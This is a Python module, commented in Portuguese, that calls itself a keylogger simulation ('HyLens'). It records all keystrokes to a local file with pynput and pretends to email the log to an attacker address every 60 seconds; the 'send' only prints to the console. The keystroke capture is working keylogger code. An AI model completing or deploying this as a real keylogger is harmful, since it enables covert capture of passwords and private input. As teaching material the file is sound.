# -*- coding: utf-8 -*-
#
# HyLens: Módulo de Simulação de Keylogger
#
# Requer a biblioteca 'pynput' (pip install pynput)
# Requer a biblioteca 'smtplib' para simulação de envio de e-mail
#
import os
import time
import threading
from pynput import keyboard
from datetime import datetime

# --- Configurações ---
# Arquivo de log onde as teclas serão salvas
LOG_FILE = "keylog.txt"
# Intervalo de tempo (em segundos) para simular o envio do log
SEND_INTERVAL = 60 
# E-mail do atacante (simulação)
ATTACKER_EMAIL = "attacker_simulated@example.com"
# E-mail de origem (simulação)
SENDER_EMAIL = "victim_simulated@example.com"

def on_press(key):
    """Função chamada quando uma tecla é pressionada."""
    try:
        char = key.char
    except AttributeError:
        # Trata teclas especiais (Shift, Ctrl, Alt, etc.)
        char = f'[{key.name.upper()}]'
        
    with open(LOG_FILE, "a") as f:
        f.write(char)

def on_release(key):
    """Função chamada quando uma tecla é liberada."""
    # Para o keylogger ao pressionar a tecla ESC (apenas para controle no ambiente de teste)
    if key == keyboard.Key.esc:
        return False

def send_log_simulated():
    """Simula o envio do arquivo de log por e-mail."""
    if not os.path.exists(LOG_FILE):
        return

    try:
        with open(LOG_FILE, "r") as f:
            log_content = f.read()
            
        if not log_content.strip():
            # Não envia se o log estiver vazio
            return

        # Simulação de envio: em um ambiente real, usaria smtplib
        # Aqui, apenas registramos a simulação de envio.
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        print(f"\n[SIMULAÇÃO DE ENVIO] Log enviado em {timestamp}:")
        print(f"  De: {SENDER_EMAIL}")
        print(f"  Para: {ATTACKER_EMAIL}")
        print(f"  Conteúdo do Log (Primeiros 100 caracteres): {log_content[:100]}...")
        
        # Limpa o arquivo de log após o envio simulado
        with open(LOG_FILE, "w") as f:
            f.write("")
            
    except Exception as e:
        print(f"[ERRO DE SIMULAÇÃO] Falha ao simular o envio do log: {e}")

def schedule_send():
    """Agenda a simulação de envio do log em um intervalo fixo."""
    # Agenda a próxima execução
    threading.Timer(SEND_INTERVAL, schedule_send).start()
    send_log_simulated()

def run_keylogger():
    """Inicia o keylogger e o agendamento de envio."""
    print(f"[*] Keylogger Simulado iniciado. Pressione ESC para parar.")
    print(f"[*] Simulação de envio agendada a cada {SEND_INTERVAL} segundos.")
    
    # Inicia o agendamento de envio em uma thread separada
    schedule_send()
    
    # Inicia o listener de teclado
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
        
    print("[*] Keylogger Simulado parado.")

if __name__ == "__main__":
    # Limpa o log anterior ao iniciar
    if os.path.exists(LOG_FILE):
        os.remove(LOG_FILE)
        
    run_keylogger()
